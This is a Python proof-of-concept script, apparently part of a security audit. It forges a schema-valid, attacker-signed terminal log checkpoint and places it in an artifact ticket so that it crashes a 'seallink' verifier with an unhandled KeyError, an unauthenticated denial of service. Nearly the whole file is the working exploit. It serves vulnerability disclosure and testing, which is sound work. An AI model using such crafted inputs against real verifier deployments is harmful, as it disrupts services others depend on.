"""PoC-08 (HIGH): Unauthenticated remote verifier crash (KeyError: 'next_log_vout') via wire-valid terminal checkpoint hint in verify_log_checkpoint / _verify_log_tracked_item / verify_artifact_ticket."""
from __future__ import annotations

import copy
import sys
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent))
import _helpers as H
import seallink_ref as sl
import seallink_verifier as sv


def main() -> None:
    chain_d = H.make_chain()
    notary = H.register_actor(chain_d, "id/crash-notary", "cn-own", {"notary": H.kp("cn-notary")})
    log = H.LogBuilder(chain_d, notary, "notary", label="crash-log")

    art_digest = H.h32("crash-art")
    art_id = {"digest": art_digest, "scheme": "sha256"}
    tid = sl.artifact_target_id(art_id)

    # Honest public log with seq=1 and seq=2 confirmed on-chain
    act = H.make_notary_act(
        notary, artifact_digest=art_digest, claims=[{"claim_id": "audit/safe", "verdict": "pass"}],
        lifecycle="log_tracked", log_id=log.log_id,
    )
    cp1, tx1, bp1 = log.append_checkpoint(height=749200, batch_entries=[(0x01, act)])
    cp2, tx2, _ = log.append_checkpoint(height=749210)

    # ATTACK: Unauthenticated attacker (ZERO access to notary's keys!) fabricates a wire-valid,
    # self-signed terminal=true checkpoint with same log_id and seq = head_cp.seq - 1 = 1!
    atk_key = H.kp("random-unauthenticated-attacker")
    fake_term_cp_payload = {
        "batch_count": 0,
        "batch_root": sl.EMPTY_BATCH_ROOT,
        "checkpoints_root": sl.EMPTY_CHECKPOINTS_ROOT,
        "cumulative_entries_count": 0,
        "denials_root": sl.SMT_EMPTY_ROOT,
        "genesis": H.GENESIS_MAIN,
        "genesis_seal_outpoint": copy.deepcopy(log.gen_op),
        "issuer": copy.deepcopy(notary["role_pins"]["notary"]),
        "log_id": log.log_id,
        "network": "main",
        "prev_log_outpoint": copy.deepcopy(log.gen_op),
        "role": "notary",
        "seq": 1,
        "terminal": True,  # OMITS next_log_vout & next_log_policy (valid permanent EOL schema!)
        "type": "seallink-log-checkpoint/1",
    }
    fake_term_cp = sl.sign_envelope(fake_term_cp_payload, [atk_key["sk"]])

    policy = {
        "allow_reinstatement": True,
        "mode": "standard",
        "quorum_m": 1,
        "required_claims": ["audit/safe"],
        "trusted_notaries": [{"log_id": log.log_id, "notary_pin": notary["name_pin"]}],
    }
    crash_ticket = {
        "artifact_identity": art_id,
        "genesis": H.GENESIS_MAIN,
        "network": "main",
        "notarizations": [{
            "act_smt_proof": sl.smt_prove({}, f"act:{sl.object_id(act['payload'])}|*"),
            "batch_proof": bp1[sl.log_entry_digest(0x01, sl.content_addr(act))],
            "checkpoint": fake_term_cp,        # Wire-valid terminal cp at seq=1!
            "checkpoint_txid": tx1,
            "head_checkpoint": cp2,            # Real confirmed seq=2 head!
            "head_checkpoint_txid": tx2,
            "notary_act": act,
            "target_smt_proof": sl.smt_prove({}, f"target:{tid}|*"),
        }],
        "target_sha256": tid,
        "type": "seallink-ticket/1",
    }

    chain = sv.ChainView(chain_d)
    verifier = H.make_verifier()

    # Confirm the ticket itself passes 100% wire & Draft 2020-12 schema validation!
    ok_w, _ = verifier._verify_object_wire(crash_ticket, expected_type="seallink-ticket/1")
    assert ok_w, "Crash ticket must be wire- and schema-valid!"

    # Trigger crash via verify_artifact_ticket (also hits verify_credential, verify_notary_act, verify_release)
    crashed = False
    try:
        verifier.verify_artifact_ticket(crash_ticket, policy, chain, journal=H.make_journal("poc08"))
    except KeyError as exc:
        crashed = True
        print(f"Unhandled exception triggered in verify_artifact_ticket: {type(exc).__name__}: {exc}")
        assert exc.args == ("next_log_vout",)
    assert crashed, "Expected KeyError('next_log_vout') crash!"
    print("POC-08 CONFIRMED: Unauthenticated wire-valid seallink-ticket/1 crashed verifier with KeyError: 'next_log_vout'!")


if __name__ == "__main__":
    main()
